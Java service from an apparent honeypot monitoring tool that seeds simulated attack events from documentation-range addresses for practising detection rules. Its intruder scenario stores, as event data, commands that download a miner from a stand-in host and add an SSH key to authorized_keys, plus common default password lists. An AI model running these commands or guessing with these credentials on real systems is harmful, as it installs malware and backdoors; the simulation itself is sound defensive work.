package com.straja.incident.attack;

import java.time.Clock;
import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.Random;
import java.util.UUID;

import com.straja.common.security.ActorResolver;
import com.straja.incident.service.ConflictRetry;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.stereotype.Service;

/**
 * A made-up night at the honeypot, so that rules, incidents and messages can be tried without one.
 * The addresses come from the ranges reserved for documentation (RFC 5737): they belong to nobody, and
 * intel-service refuses to look them up. Nothing is attacked and nothing leaves Straja.
 */
@Service
public class PracticeRun {

    private static final Logger log = LoggerFactory.getLogger(PracticeRun.class);

    private static final List<String> USERNAMES = List.of("root", "admin", "user", "test", "ubuntu", "pi", "oracle", "guest");
    private static final List<String> PASSWORDS =
            List.of("123456", "admin", "password", "root", "raspberry", "12345678", "qwerty", "letmein", "1234");

    private final AttackWriter writer;
    private final Clock clock;

    public PracticeRun(AttackWriter writer, Clock clock) {
        this.writer = writer;
        this.clock = clock;
    }

    public void start() {
        Script script = new Script(clock.instant());
        script.background();
        script.passwordGuesser("198.51.100.7");
        script.usernameGuesser("198.51.100.140");
        script.intruder("203.0.113.24");
        List<AttackerProfile> profiles = List.of(
                new AttackerProfile("198.51.100.7", "BR", "AS64496", "Example Telecom", 78),
                new AttackerProfile("198.51.100.140", "VN", "AS64497", "Example Mobile", 64),
                new AttackerProfile("203.0.113.24", "NL", "AS64498", "Example Hosting", 96),
                new AttackerProfile("192.0.2.88", "US", "AS64499", "Example Cloud", 12),
                new AttackerProfile("192.0.2.31", "DE", "AS64500", "Example Server", 41));
        ConflictRetry.run(() -> {
            writer.replacePractice(script.events, profiles);
            return null;
        });
        log.info("Practice attack started by {}: {} events", ActorResolver.currentActor(), script.events.size());
    }

    public void remove() {
        ConflictRetry.run(() -> {
            writer.removePractice();
            return null;
        });
        log.info("Practice data removed by {}", ActorResolver.currentActor());
    }

    private static final class Script {

        private final List<AttackEvent> events = new ArrayList<>();
        private final Random random = new Random();
        private final Instant now;

        Script(Instant now) {
            this.now = now;
        }

        /** Slow scanning during the last day: visible in the charts, too slow for any rule. */
        void background() {
            for (int hour = 1; hour < 23; hour++) {
                Duration ago = Duration.ofMinutes(hour * 60L + random.nextInt(50));
                String ip = random.nextBoolean() ? "192.0.2.88" : "192.0.2.31";
                add(AttackEventType.CONNECTION, ip, null, null, null, ago);
                for (int i = random.nextInt(4); i > 0; i--) {
                    add(AttackEventType.LOGIN_FAILED, ip, pick(USERNAMES), pick(PASSWORDS), null, ago.minusSeconds(i));
                }
            }
        }

        void passwordGuesser(String ip) {
            for (int i = 0; i < 40; i++) {
                add(AttackEventType.LOGIN_FAILED, ip, "root", pick(PASSWORDS), null, Duration.ofSeconds(1500 - i * 5L));
            }
        }

        void usernameGuesser(String ip) {
            for (int i = 0; i < USERNAMES.size(); i++) {
                add(AttackEventType.LOGIN_FAILED, ip, USERNAMES.get(i), "123456", null, Duration.ofSeconds(1100 - i * 20L));
            }
        }

        void intruder(String ip) {
            for (int i = 0; i < 12; i++) {
                add(AttackEventType.LOGIN_FAILED, ip, "pi", PASSWORDS.get(i % PASSWORDS.size()), null,
                        Duration.ofSeconds(600 - i * 4L));
            }
            add(AttackEventType.LOGIN_SUCCEEDED, ip, "pi", "raspberry", null, Duration.ofSeconds(540));
            List<String> commands = List.of("uname -a", "cat /proc/cpuinfo", "cd /tmp",
                    "wget http://malware.example/miner.sh", "chmod +x miner.sh", "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys");
            for (int i = 0; i < commands.size(); i++) {
                add(AttackEventType.COMMAND, ip, null, null, commands.get(i), Duration.ofSeconds(520 - i * 15L));
            }
            add(AttackEventType.FILE_DOWNLOAD, ip, null, null, "http://malware.example/miner.sh", Duration.ofSeconds(474));
        }

        private void add(AttackEventType type, String ip, String username, String password, String command, Duration ago) {
            events.add(new AttackEvent(UUID.randomUUID().toString(), type, ip, username, password, command, null,
                    "practice", now.minus(ago)));
        }

        private String pick(List<String> values) {
            return values.get(random.nextInt(values.size()));
        }
    }
}
